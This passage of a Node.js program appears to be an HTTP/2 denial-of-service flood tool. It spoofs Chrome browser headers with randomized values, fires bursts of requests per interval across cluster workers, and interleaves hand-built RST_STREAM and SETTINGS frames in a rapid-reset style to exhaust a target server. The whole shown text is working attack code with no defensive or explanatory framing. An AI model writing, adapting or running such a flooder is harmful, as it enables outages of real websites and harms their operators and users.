                            updatedHeaders["upgrade-insecure-requests"] = "1";
                            updatedHeaders["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";
                            updatedHeaders["sec-fetch-site"] = "none";
                            updatedHeaders["sec-fetch-mode"] = "navigate";
                            updatedHeaders["sec-fetch-user"] = `${randomString}`;
                            break;
                        case 10:
                            updatedHeaders["sec-ch-ua"] = `"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`;
                            updatedHeaders["sec-ch-ua-mobile"] = "?0";
                            updatedHeaders["sec-ch-ua-platform"] = `"Windows"`;
                            updatedHeaders["upgrade-insecure-requests"] = "1";
                            updatedHeaders["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";
                            updatedHeaders["sec-fetch-site"] = "none";
                            updatedHeaders["sec-fetch-mode"] = "navigate";
                            updatedHeaders["sec-fetch-user"] = "?1";
                            updatedHeaders["sec-fetch-dest"] = `${randomString}`;
                            break;
                        case 11:
                            updatedHeaders["sec-ch-ua"] = `"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`;
                            updatedHeaders["sec-ch-ua-mobile"] = "?0";
                            updatedHeaders["sec-ch-ua-platform"] = `"Windows"`;
                            updatedHeaders["upgrade-insecure-requests"] = "1";
                            updatedHeaders["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";
                            updatedHeaders["sec-fetch-site"] = "none";
                            updatedHeaders["sec-fetch-mode"] = "navigate";
                            updatedHeaders["sec-fetch-user"] = "?1";
                            updatedHeaders["sec-fetch-dest"] = "document";
                            updatedHeaders["accept-encoding"] = `${randomString}`;
                            break;
                        case 12:
                            updatedHeaders["sec-ch-ua"] = `"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`;
                            updatedHeaders["sec-ch-ua-mobile"] = "?0";
                            updatedHeaders["sec-ch-ua-platform"] = `"Windows"`;
                            updatedHeaders["upgrade-insecure-requests"] = "1";
                            updatedHeaders["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7";
                            updatedHeaders["sec-fetch-site"] = "none";
                            updatedHeaders["sec-fetch-mode"] = "navigate";
                            updatedHeaders["sec-fetch-user"] = "?1";
                            updatedHeaders["sec-fetch-dest"] = "document";
                            updatedHeaders["accept-encoding"] = "gzip, deflate, br, zstd";
                            break;
                        default:
                            break;
                    }
                    
                    return updatedHeaders;
                };
                
                if (streamId >= Math.floor(rps / 5)) {
                    let updatedHeaders = headers2(currenthead);
                    
                    Object.entries(updatedHeaders).forEach(([key, value]) => {
                        if (!headers.some(h => h[0] === key.trim())) {
                            headers.push([key.trim(), value.trim()]);
                        }
                    });
                }
                
                const updatedHeaders = headers2(currenthead);
                let dynHeaders = shuffleObject({
                    ...taoDoiTuongNgauNhien(),
                    ...taoDoiTuongNgauNhien(),
                });
                
                const head = {
                    ...dynHeaders,
                    ...headers,
                    ...updatedHeaders,
                };
                
                if (!tlsSocket || tlsSocket.destroyed || !tlsSocket.writable) return;
                
                for (let i = 0; i < rps; i++) {
                    const priorityWeight = Math.floor(Math.random() * 256);
                    const requestPromise = new Promise((resolve, reject) => {
                        const request = client.request(head, {
                            weight: priorityWeight,
                            parent:0,
                            exclusive: true,
                            endStream: true,
                            dependsOn: 0,
                        });
                        
                        request.setEncoding('utf8');
                        let data = 0;
                        request.on('data', (chunk) => {
                            data += chunk;
                        });
                        
                        request.on('response', response => {
                            const responseTime = Date.now() - startTime;
                            rateManager.updateSessionStats(session, response.statusCode, response.headers, responseTime, parsed.path);
                            
                            request.close(http2.constants.NO_ERROR);
                            request.destroy();
                            resolve(data);
                        });
                        
                        request.on('end', () => {
                            count++;
                            if (count === time * rps) {
                                clearInterval(intervalId);
                                client.close(http2.constants.NGHTTP2_CANCEL);
                                client.goaway(1, http2.constants.NGHTTP2_HTTP_1_1_REQUIRED, Buffer.from('GO AWAY'));
                            } else if (count=== rps) {
                                client.close(http2.constants.NGHTTP2_CANCEL);
                                client.destroy();
                                clearInterval(intervalId);
                            }
                            reject(new Error('Request timed out'));
                        });
                        
                        request.end(http2.constants.ERROR_CODE_PROTOCOL_ERROR);
                    });
                    
                    const packed = Buffer.concat([
                        Buffer.from([0x80, 0, 0, 0, 0xFF]),
                        hpack.encode(head)
                    ]);
                    
                    const flags = 0x1 | 0x4 | 0x8 | 0x20;
                    const encodedFrame = encodeFrame(streamId, 1, packed, flags);
                    const frame = Buffer.concat([encodedFrame]);
                    
                    if (streamIdReset >= 5 && (streamIdReset - 5) % 10 === 0) {
                        tlsSocket.write(Buffer.concat([
                            encodeFrame(streamId, 0, 0x3, Buffer.from([0x0, 0x0, 0x8, 0x0]), 0x0),
                            frame
                        ]));
                    } else if (streamIdReset >= 2 && (streamIdReset -2) % 4 === 0) {
                        tlsSocket.write(Buffer.concat([
                            encodeFrame(streamId, 0, 0x3, Buffer.from([0x0, 0x0, 0x8, 0x0]), 0x0),
                            encodeFrame(0, 4, Buffer.from(JSON.stringify(clasq)), 0)
                        ]));
                    }
                    
                    streamIdReset += 2;
                    streamId += 2;
                    requests.push({ requestPromise, frame });
                }
                
                try {
                    await Promise.all(requests.map(({ requestPromise }) => requestPromise));
                } catch (error) {
                    // Silent fail
                }
                
                const requestPromise2 = new Promise((resolve, reject) => {
                    const priorityWeight = Math.floor(Math.random() * 256);
                    const request2 = client.request(head, {
                        priority: 1,
                        weight: priorityWeight,
                        parent: 0,
                        exclusive: true,
                    });
                    
                    request2.setEncoding('utf8');
                    let data2 = '';
                    
                    request2.on('data', (chunk) => {
                        data2 += chunk;
                    });
                    
                    request2.on('response', (res2) => {
                        const responseTime = Date.now() - startTime;
                        rateManager.updateSessionStats(session, res2.statusCode, res2.headers, responseTime, parsed.path);
                        
                        request2.close(http2.constants.NO_ERROR);
                        request2.destroy();
                        resolve(data2);
                    });
                    
                    request2.on('end', () => {
                        count++;
                        if (count === time * rps) {
                            clearInterval(intervalId);
                            client.close(http2.constants.NGHTTP2_CANCEL);
                            client.goaway(1, http2.constants.NGHTTP2_HTTP_1_1_REQUIRED, Buffer.from('GO AWAY'));
                        } else if (count === rps) {
                            client.close(http2.constants.NGHTTP2_CANCEL);
                            client.destroy();
                            clearInterval(intervalId);
                        }
                        reject(new Error('Request timed out'));
                    });
                    
                    request2.end(http2.constants.ERROR_CODE_PROTOCOL_ERROR);
                });
                
                requests1.push({ requestPromise: requestPromise2 });
                await Promise.all(requests1.map(({ requestPromise }) => requestPromise));
            }, 500);
        });
        
        client.on("close", () => {
            client.destroy();
            tlsSocket.destroy();
            socket.destroy();
            return;
        });
        
        client.on("error", error => {
            if (error.code === 'ERR_HTTP2_GOAWAY_SESSION') {
                // Pause requests briefly
                setTimeout(() => {}, 2000);
            } else if (error.code === 'ECONNRESET') {
                setTimeout(() => {}, 2000);
            }
            
            client.destroy();
            tlsSocket.destroy();
            socket.destroy();
            return;
        });
    });
    
    connection.on('error', (error) => {
        connection.destroy();
        // Silent fail
    });
    
    connection.on('timeout', () => {
        connection.destroy();
        return;
    });
    
    connection.end();
}

// Cleanup on exit
process.on('SIGINT', () => {
    console.log('Cleaning up resources...');
    ResourceManager.cleanup();
    process.exit(0);
});

process.on('SIGTERM', () => {
    ResourceManager.cleanup();
    process.exit(0);
});

// Worker health check
if (!cluster.isMaster) {
    setInterval(() => {
        const resources = ResourceManager.checkResources();
        if (cluster.worker.id === 1) {
            console.log(`[Worker ${cluster.worker.id}] Memory: ${(resources.memoryUsage * 100).toFixed(1)}%, ` +
                       `CPU: ${(resources.cpuUsage * 100).toFixed(1)}%, ` +
                       `Connections: ${ResourceManager.getActiveConnections()}`);
        }
    }, 60000);
}